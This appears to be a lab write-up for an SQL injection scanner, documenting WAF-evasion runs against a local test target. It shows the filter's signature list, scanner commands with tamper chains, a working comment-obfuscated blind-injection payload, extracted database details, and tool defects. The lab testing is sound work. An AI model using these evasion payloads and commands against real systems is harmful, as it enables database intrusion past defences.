# LAB-08 — WAF evasion, tamper chains, and the circuit breaker

**Target** `http://127.0.0.1:8000/mysql/waf?id=1`
**Transcripts** [`08a` blocked baseline](../transcripts/LAB-08a-waf-blocked-baseline.txt) ·
[`08b` auto-tamper](../transcripts/LAB-08b-waf-auto-tamper.txt) ·
[`08c` explicit chain](../transcripts/LAB-08c-waf-explicit-tamper.txt) ·
[`08d` the limit](../transcripts/LAB-08d-waf-infoschema-limit.txt)

## The target

The same boolean-blind sink as LAB-01, behind a signature filter that decodes the
query string first (as a real inline WAF would) and returns `403` with a
`Server: cloudlab-waf/1.0` banner on any of:

```python
WAF_SIGS = [r"\bunion\b", r"\bselect\b", r"\bor\b\s+\d", r"\band\b\s+\d",
            r"information_schema", r"\bsleep\s*\(", r"\bfrom\b", r"'",
            r"\bORD\b", r"\bmid\s*\("]
```

```
id=1                                  -> 200
id=1 AND 1=1                          -> 403
id=1 AND ORD(MID(DATABASE(),1,1))>100 -> 403
```

## 08a — no tamper: blocked, and the scan stops itself

```sh
sqlex -u ".../mysql/waf?id=1" -t B -b --skip-waf
```

```
[STATS] 14 requests in 182.0s | 12 blocked
[ABORTED] 12 consecutive blocked responses (last HTTP 403) — stop and change
          source IP or tamper chain before continuing
```

This is the behaviour worth having. Rather than hammering out thousands of
requests against a filter that is refusing all of them — burning the source IP
and filling the defender's console — pacing backs off on the 403 streak and the
run aborts with an actionable message. 14 requests, then stop.

## 08b — `--auto-tamper`: fingerprint, then guess

```sh
sqlex -u ".../mysql/waf?id=1" -t B -b --auto-tamper --identify-waf --current-db
```

```
[WARNING] requests are being blocked by an unidentified WAF/IPS
          (block page pattern: (?i)(access|request)\s+(is\s+)?(denied|blocked|forbidden|rejected))
[INFO] auto-tamper enabled: space2comment -> randomcase -> between -> charencode
[SUCCESS] 'id' is vulnerable
[INFO] current database: ''
[STATS] 30 requests in 18.1s | 10 blocked
```

Honest result: the generic chain is **enough to detect** the injection and **not
enough to exploit it**. Detection payloads are simple arithmetic, so
`space2comment` alone defeats `\band\b\s+\d`. Extraction payloads need `ORD(` and
`MID(`, which this chain does not disguise, so `current_db` comes back empty.

`--auto-tamper` picks from a WAF fingerprint; this WAF is not a product it knows,
so it falls back to a generic chain. It does not escalate when extraction starts
getting blocked. Treat it as a starting point, not an answer.

## 08c — explicit chain: full extraction through the filter

```sh
sqlex -u ".../mysql/waf?id=1" -t B -b --skip-waf \
      --tamper "space2comment,versionedmorekeywords" \
      --threads 8 --banner --current-db --current-user --hostname
```

```
[INFO] banner: '8.4.11'
[INFO] current user: 'root@%'
[INFO] current database: 'shop'
[INFO] hostname: 'e8eb30d34fbf'
[STATS] 257 requests in 2.5s | 1 blocked
```

What goes on the wire:

```
id=1/**//*!50000AND*//**//*!50000ORD(*//*!50000MID(*/LENGTH(/*!50000DATABASE(*/)),1,1))>79
```

- `space2comment` turns spaces into `/**/`, so `\band\b\s+\d` no longer matches.
- `versionedmorekeywords` wraps keywords in MySQL version comments. `/*!50000ORD*/`
  is executed by MySQL as `ORD` but the literal is no longer at a word boundary,
  so `\bORD\b` misses it.

One blocked request (the initial heuristic probe, which contains a quote), then
clean extraction.

## 08d — where it stops: `information_schema`

```sh
sqlex ... --tamper "space2comment,versionedmorekeywords" -D shop --tables
```

Table enumeration needs `INFORMATION_SCHEMA.TABLES`, and the WAF matches that
string literally. Comment-wrapping does not help — `/*!50000INFORMATION_SCHEMA*/`
still *contains* `information_schema` — so every table-name probe is blocked and
the run stalls in backoff until it is killed:

```
[THROTTLE] 3 consecutive blocked responses (HTTP 403) — backing off to 30s; consider --tamper or --stealth
[INFO] database 'shop' tables:
  [1]
[STATS] 62 requests in 900.0s | 35 blocked
```

(900s is the harness cap on the transcript, not a natural end.) Note the shape of
the failure: an empty table name rather than an error. Detection succeeded, so
the tool believes it has a working oracle; it cannot tell that the *answers* are
403 pages rather than false conditions.

The tamper that would defeat a literal match is `randomcomments`, which splits
keywords (`INFORMA/**/TION_SCHEMA`). It does not rescue this case:

- it only splits keywords of 4+ characters, so `AND`, `ORD` and `MID` are left
  alone and still need the other tampers;
- the quoted payload variants (`') AND ...`) contain a `'`, which this WAF blocks
  outright, and no tamper in the set removes quotes. Enough of those get blocked
  to trip the circuit breaker before a working variant is reached.

So: **against this filter, sqlex reaches the DBMS banner, user, database and
hostname, but not the schema.** That is a real limitation of the tamper set, and
it is recorded here rather than tuned away.

## Defects this lab exposed

- `versionedmorekeywords` produced `/*!50000MID*/(...)`. MySQL only resolves a
  builtin when nothing separates the name from its parenthesis, so this became a
  call to a non-existent user function: `ERROR 1630: FUNCTION shop.MID does not
  exist`. Every function call the tamper touched was broken
  ([FIXES.md #13](../FIXES.md)).
- Tampering silently switched itself off for any payload starting with a breakout
  quote — the quote-tracking treated the SQL after the quote as string data.
  Payloads went out untampered, straight into the WAF: 79 blocked requests and an
  aborted scan (#14).
- `space2comment` rewrote the space in `-- wXyW`, and MySQL only treats `--` as a
  comment when real whitespace follows, so the commented-out tail came back to
  life as SQL (#15).
